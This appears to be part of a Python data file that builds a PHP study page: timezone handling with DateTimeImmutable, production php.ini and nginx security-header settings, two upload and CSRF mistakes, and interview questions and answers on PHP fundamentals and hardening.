 "body": "Store time in UTC and convert at the edges, because a timestamp without a timezone is a number that means nothing. In PHP that means a default timezone of UTC, DateTimeImmutable everywhere, and a conversion to the user's zone only when formatting for display. DateTime is mutable, so a function that takes one and calls modify changes the caller's object, which is why DateTimeImmutable is the safer default and why passing DateTime around is a common source of surprises. Relative arithmetic is where the real bugs live: adding one day across a daylight saving change is not the same as adding 24 hours, so use modify with a day interval when you mean a calendar day, and add a DateInterval when you mean elapsed time. Parsing needs the same care: createFromFormat with the exclamation mark resets the fields you did not specify rather than filling them from now, and a string that looks like a date is not a date until it parses, so check the return value. Comparing uses the object, not the string, and equal instants in different zones compare equal. For display, intl formats in the user's locale and zone rather than formatting with a hard coded pattern. The mistake people make is storing local time and adding a timezone column later, by which point nobody can tell which rows were written before the change.",
 "code": """<?php
declare(strict_types=1);

date_default_timezone_set("UTC");

$placedAt = new DateTimeImmutable("2026-03-01 09:14:22", new DateTimeZone("UTC"));

// store UTC, render in the user's zone
$user = new DateTimeZone("Asia/Kolkata");
echo $placedAt->setTimezone($user)->format("Y-m-d H:i:s T"), PHP_EOL;   // 2026-03-01 14:44:22 IST
echo $placedAt->format(DATE_ATOM), PHP_EOL;                            // 2026-03-01T09:14:22+00:00

// a calendar day is not 24 hours: across a DST change they differ
$dst = new DateTimeImmutable("2026-03-28 12:00:00", new DateTimeZone("Europe/London"));
echo $dst->modify("+1 day")->format("Y-m-d H:i T"), PHP_EOL;           // 2026-03-29 12:00 BST
echo $dst->modify("+24 hours")->format("Y-m-d H:i T"), PHP_EOL;        // 2026-03-29 13:00 BST

// parsing: the exclamation mark resets unspecified fields instead of using now
$parsed = DateTimeImmutable::createFromFormat("!Y-m-d", "2026-03-01", new DateTimeZone("UTC"));
if ($parsed === false) {
    throw new RuntimeException("unparseable date");
}
echo $parsed->format(DATE_ATOM), PHP_EOL;                              // 2026-03-01T00:00:00+00:00

// equal instants in different zones are equal
$same = new DateTimeImmutable("2026-03-01 14:44:22", new DateTimeZone("Asia/Kolkata"));
var_dump($placedAt == $same);                                          // true

// for display, format in the user's locale rather than a hard coded pattern
$fmt = new IntlDateFormatter("en_IN", IntlDateFormatter::MEDIUM, IntlDateFormatter::SHORT, "Asia/Kolkata");
echo $fmt->format($placedAt), PHP_EOL;

// the boundary: convert once, at the edge
function toStorage(DateTimeInterface $at): string
{
    return (new DateTimeImmutable("@" . $at->getTimestamp()))->format("Y-m-d H:i:s");
}
echo toStorage($same), PHP_EOL;                                        // 2026-03-01 09:14:22""",
})

C.append({
 "name": "Security headers and configuration",
 "lang": "bash",
 "body": "The PHP defaults are tuned for a developer's machine, and a production server that keeps them is a server that prints stack traces to strangers and executes a file someone uploaded. The configuration side is a short list that matters: display_errors off and log_errors on with the log outside the document root, expose_php off so the version is not advertised, session cookies marked secure, httponly and samesite, allow_url_include off, and open_basedir to keep a compromised script from reading the filesystem. Then the headers, which the application or the web server sends on every response: a content security policy that stops injected script from running, HSTS so the first request is not downgraded, nosniff so a JSON response is not sniffed as HTML, frame-ancestors to stop clickjacking, and a referrer policy that does not leak full URLs to third parties. The trap in a PHP deployment is that headers set in the application can be overwritten or duplicated by the web server, so decide which layer owns each one and verify with a real response rather than with the source. The mistake people make is adding a strict CSP to an application that still has inline event handlers, then removing the CSP when the site breaks instead of removing the inline handlers.",
 "code": """# php.ini, production values
display_errors = Off
display_startup_errors = Off
log_errors = On
error_log = /var/log/php/error.log
expose_php = Off
allow_url_include = Off
allow_url_fopen = Off
open_basedir = /var/www/app:/var/lib/app/uploads:/tmp
upload_max_filesize = 5M
post_max_size = 6M
session.cookie_secure = 1
session.cookie_httponly = 1
session.cookie_samesite = Lax
session.use_strict_mode = 1
session.gc_maxlifetime = 1800

# the same headers from the web server, so they apply to static files too
server {
    listen 443 ssl http2;
    server_name app.example.com;

    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Referrer-Policy "strict-origin-when-cross-origin" always;
    add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'" always;

    location / {
        try_files $uri /index.php$is_args$args;
    }

    location ~ \\.php$ {
        include fastcgi_params;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        fastcgi_pass unix:/run/php/php8.3-fpm.sock;
        fastcgi_hide_header X-Powered-By;
    }

    # uploads are served by a script, never executed from the webroot
    location ^~ /var/lib/app/uploads/ {
        deny all;
    }
}

# verify what the browser actually receives, rather than what the config says
curl -sSI https://app.example.com/ | grep -Ei "strict-transport|content-security|x-content-type|server"
""",
})

PAGE["concepts"].extend(C)

PAGE["mistakes"].extend([
 {
  "title": "Trusting the browser supplied mime type",
  "wrong": "The upload check reads $_FILES['receipt']['type'], sees image/jpeg, and moves the file into the webroot with the client's filename.",
  "right": "Detect the type from the bytes with finfo, decode images to prove they are images, generate the stored name, and keep the file outside the document root.",
  "why": "The type field is whatever the client sent, and the filename can contain a path or an executable extension. Both are attacker controlled, so neither can be a validation decision.",
 },
 {
  "title": "Comparing a CSRF token with the equality operator",
  "wrong": "The handler checks if ($_POST['csrf_token'] === $_SESSION['csrf_token']), and the token is the same for every form for the life of the session.",
  "right": "hash_equals on a per session or per form token, rotated on login, with state changes refused on GET and missing tokens failing closed.",
  "why": "String comparison returns at the first differing byte, which leaks how much of a guess was right. hash_equals is constant time, and rotation bounds the value of a leaked token.",
 },
])

PAGE["interview"].extend([
 {"q": "What is the difference between cloning an object and assigning it?",
  "a": "Assigning copies the handle, so both variables point at the same instance and a change through one is visible through the other. Cloning creates a new object with copied properties, but any object a property points at is still shared, so a deep copy needs __clone to clone the nested objects as well."},
 {"q": "How do you stop CSRF on a form that relies on a session cookie?",
  "a": "A random token stored in the session, rendered into the form, and compared on the server with hash_equals. SameSite cookies reduce the exposure but do not replace the token. Rotate on login, refuse state changes on GET, and make a missing token fail closed rather than skipping the check."},
 {"q": "Walk me through validating an image upload safely.",
  "a": "Check the error code first, enforce a size cap, confirm is_uploaded_file, detect the mime type from the bytes with finfo, decode the image with getimagesize to prove it is one, generate the stored filename, and move it outside the webroot with move_uploaded_file. Serve it through a script that sets the content type, and never execute anything from the upload directory."},
 {"q": "Interface, abstract class or trait?",
  "a": "Interface for the contract a caller depends on, so a class can implement several. Abstract class when subclasses genuinely share state and behaviour, accepting that a class has one parent. Trait for behaviour with no natural parent, with collisions resolved explicitly, and never as a type. Composition is usually better than all three when the goal is reuse."},
 {"q": "Why use a generator instead of returning an array?",
  "a": "Memory and laziness. A generator holds one element at a time, so a million row file or an unbounded sequence costs constant memory, and a pipeline of generators processes each element through every stage before the next one is read. The costs are that it is single use, cannot be rewound, and must not be collapsed into an array just to count it."},
 {"q": "How do you handle timezones in a PHP application?",
  "a": "Store UTC, use DateTimeImmutable, and convert to the user's zone only for display. Use modify with a day interval when you mean a calendar day, since a DST change makes a day 23 or 25 hours, and add a DateInterval when you mean elapsed time. Parse with createFromFormat and the exclamation mark so unspecified fields are reset rather than taken from now, and check the return value."},
 {"q": "Which PHP configuration settings matter most in production?",
  "a": "display_errors off with log_errors on and the log outside the webroot, expose_php off, session cookies secure httponly and samesite with strict mode, allow_url_include off, and open_basedir set. Then the response headers: CSP, HSTS, nosniff and frame-ancestors, sent from the web server so they cover static files, and verified with a real response."},
])

INTERVIEW_KINDS.extend(["fundamentals", "practical", "practical", "fundamentals", "practical", "practical", "practical"])
